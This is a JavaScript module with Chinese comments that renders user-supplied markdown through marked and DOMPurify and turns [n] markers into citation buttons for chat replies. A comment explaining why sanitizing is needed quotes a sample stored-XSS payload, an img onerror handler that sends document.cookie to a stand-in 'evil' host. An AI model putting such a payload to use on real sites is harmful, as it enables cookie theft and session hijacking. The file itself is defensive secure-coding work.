/* markdown 渲染：marked → HTML → DOMPurify 清洗
 *
 * 为什么必须清洗：原文来自用户上传的文件，markdown 允许内嵌原始 HTML。
 * 有人写 <img src=x onerror="fetch('http://evil/'+document.cookie)">，
 * 直接 v-html 就是存储型 XSS。DOMPurify 会剥掉 <script>、on* 属性、javascript: 链接。
 *
 * 也不能用 v-html 直接渲染 marked 的输出——marked 本身不做任何转义。
 */
import { marked } from 'marked';
import DOMPurify from 'dompurify';

marked.setOptions({
  gfm: true, // 表格 / 任务列表 / 删除线
  breaks: true, // 单个换行也断行（中文笔记常常一句一行）
});

export function renderMarkdown(src) {
  if (!src) return '';
  const raw = marked.parse(String(src));
  return DOMPurify.sanitize(raw, { USE_PROFILES: { html: true } });
}

/* 聊天正文：markdown + 把 [n] 变成可点的引用角标
 *
 * 四个必须绕开的坑：
 * 1. 只能动「文本节点」，跳过 <code>/<pre>/<a> —— 笔记里的 `list[0]`、`arr[1]`
 *    不能被当成引用角标（LangGraph 笔记里这类写法满地都是）。
 * 2. 编号怎么对应资料：agent 模式下工具会给每条 chunk 一个本轮唯一的 `cite`，
 *    正文里的 `[3]` 就是 `cite === 3` 那条（**不能按下标猜**：并发调工具时收集顺序会乱，
 *    展开块还会插在中间）。老消息（prepass 时代）没有 cite 字段，退回"第 n 条"的老语义。
 * 3. 对不上任何资料的编号（模型编出来的 [9]）原样保留，不能凭空造角标。
 * 4. 这里插入的按钮是自己 createElement 造的，不是外来 HTML，
 *    所以放在 DOMPurify 之后做是安全的；反过来（先插再清洗）会被剥掉 class。
 */
export function renderChatMarkdown(src, sources = []) {
  const html = renderMarkdown(src);
  const list = Array.isArray(sources) ? sources : [];
  if (!list.length) return html;

  // cite → 资料下标；同一 cite 理论上不该出现两次，出现就取第一条
  const byCite = new Map();
  list.forEach((s, i) => {
    const c = Number(s && s.cite);
    if (Number.isFinite(c) && c > 0 && !byCite.has(c)) byCite.set(c, i);
  });
  const hasCite = byCite.size > 0;

  const box = document.createElement('div');
  box.innerHTML = html;

  const walker = document.createTreeWalker(box, NodeFilter.SHOW_TEXT);
  const targets = [];
  while (walker.nextNode()) {
    const node = walker.currentNode;
    if (node.parentElement && node.parentElement.closest('code, pre, a')) continue;
    if (/\[\d+\]/.test(node.nodeValue)) targets.push(node);
  }

  for (const node of targets) {
    const text = node.nodeValue;
    const re = /\[(\d+)\]/g;
    const frag = document.createDocumentFragment();
    let last = 0;
    let hit = false;
    let m;
    while ((m = re.exec(text))) {
      const n = Number(m[1]);
      let idx;
      if (hasCite) {
        idx = byCite.has(n) ? byCite.get(n) : -1;
      } else {
        idx = n >= 1 && n <= list.length ? n - 1 : -1; // 老语义：第 n 条
      }
      if (idx < 0) continue;
      frag.append(text.slice(last, m.index));
      const btn = document.createElement('button');
      btn.type = 'button';
      btn.className = 'cite';
      btn.dataset.cite = String(n);
      btn.dataset.idx = String(idx); // 精确指向资料下标，点开时不用再猜
      btn.textContent = String(n);
      frag.append(btn);
      last = m.index + m[0].length;
      hit = true;
    }
    if (!hit) continue;
    frag.append(text.slice(last));
    node.replaceWith(frag);
  }
  return box.innerHTML;
}
